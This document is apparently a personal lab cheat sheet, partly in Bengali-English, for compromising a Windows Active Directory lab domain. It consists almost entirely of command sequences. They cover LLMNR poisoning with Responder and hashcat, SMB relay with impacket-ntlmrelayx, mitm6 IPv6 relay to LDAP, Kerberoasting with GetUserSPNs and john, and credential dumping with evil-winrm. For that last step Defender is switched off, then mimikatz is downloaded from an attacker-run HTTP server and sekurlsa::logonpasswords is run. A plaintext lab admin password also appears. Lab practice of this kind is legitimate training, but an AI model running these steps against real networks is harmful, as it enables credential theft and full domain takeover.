
## **Deploying domain,creating user&group,join vm** ##

Set ip

Host only

Off firewall

Join domain


## **LLMNRpoisoning** ##

sudo apt update

# **kali**

sudo apt install responder hashcat -y


# open terminal in kali

responder -I eth0 -dwv


##in win 10

win+R

\\network\file

-##**Kali**

mkdir lopa

cd lopa

nano hash.txt

nano password.txt

hashcat -m 5600 hash.txt password.txt






























## **SMB** ##



---**Kali Linux **

--Bash

echo "192.168.10.2" > target.txt

cat target.txt

sudo nano /etc/responder/Responder.conf


SMB = Off HTTP = Off HTTPS = Off



--Bash

sudo impacket-ntlmrelayx -tf target.txt -smb2support -i

--Bash

sudo responder -I eth0 -dw

##**server **

\\network\file

##**Kali**

nc 127.0.0.1 11000

---Plaintext

help

shares

---**if problem nc **

##**win10**

netsh advfirewall set allprofiles state off

net start lanmanserver

##kaLI

nmap -p 445 192.168.10.2







## **MITM6** ##


Sudo apt update


sudo apt install mitm6 -y


##**kali**


sudo mitm6 -i eth0 -d lopa.com



##**new terminal**

sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot




sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl -l loot


##**client10**

#cmd

ipconfig /renew6


##**Windows 10-e Microsoft Edge**



http://server1.lopa.com


#check

cd ~/Desktop/loot 


ls -la


firefox domain_users.html domain_groups.html &


##**loot folder**

domain_users.html


##**kali Terminal 2-te --no-da diye command-ta chalan:**


sudo impacket-ntlmrelayx -t ldap://192.168.10.1 -wh lopa.com --no-acl --no-da -l /home/kali/Desktop/loot


#Plaintext

http://portal.lopa.com



## **Kerberoasting Attack** ##


##PowerShell

New-ADUser -Name "SQL Service Acc" -SamAccountName "sqlservice" -UserPrincipalName 


setspn -a MSSQLSvc/sql.lopa.com:1433 sqlservice


##Kali

#date time fixed


sudo timedatectl set-ntp false

sudo date -s "2026-12-11 20:41:00"


cd /home/kali/Desktop

impacket-GetUserSPNs lopa.com/Administrator:'poi*8' -dc-ip 192.168.10.1 -request -outputfile kerberoast-hashes.txt

cat kerberoast-hashes.txt


nano password.txt


pass

Password123!

poi*8

xyz123



john --format=krb5tgs --wordlist=password.txt kerberoast-hashes.txt

john --show kerberoast-hashes.txt





## **credential dumping** ##

##Kali Terminal

sudo su
responder -I eth0 -dwv

##  **Windows 10-e **

Win + R

\\fakefolder\share

## **Kali new tab**

sudo su
evil-winrm -i 192.168.10.1 -u Administrator -p 'poi*8'

• Windows 10-er Start menu search Windows Defender

•  Virus & threat protection -> Virus & threat protection settings-er Manage settings- click 

toggle OFF:

•	Real-time protection -> Off

•	Cloud-delivered protection -> Off

•	Tamper Protection -> Off

## **Kali Terminal-e giye**

sudo su

mkdir -p /home/kali/Desktop/mimi
cp /usr/share/windows-resources/mimikatz/x64/mimikatz.exe /home/kali/Desktop/mimi/
cd /home/kali/Desktop/mimi
python3 -m http.server 8000

## **Win browser**

http://192.168.10.3:8000

•	click mimikatz.exe

•	Windows 10- --Downloads folder----mimikatz.exe- ----right-click---Run as administrator.

privilege::debug

sekurlsa::logonpasswords

https://github.com/ParrotSec/mimikatz





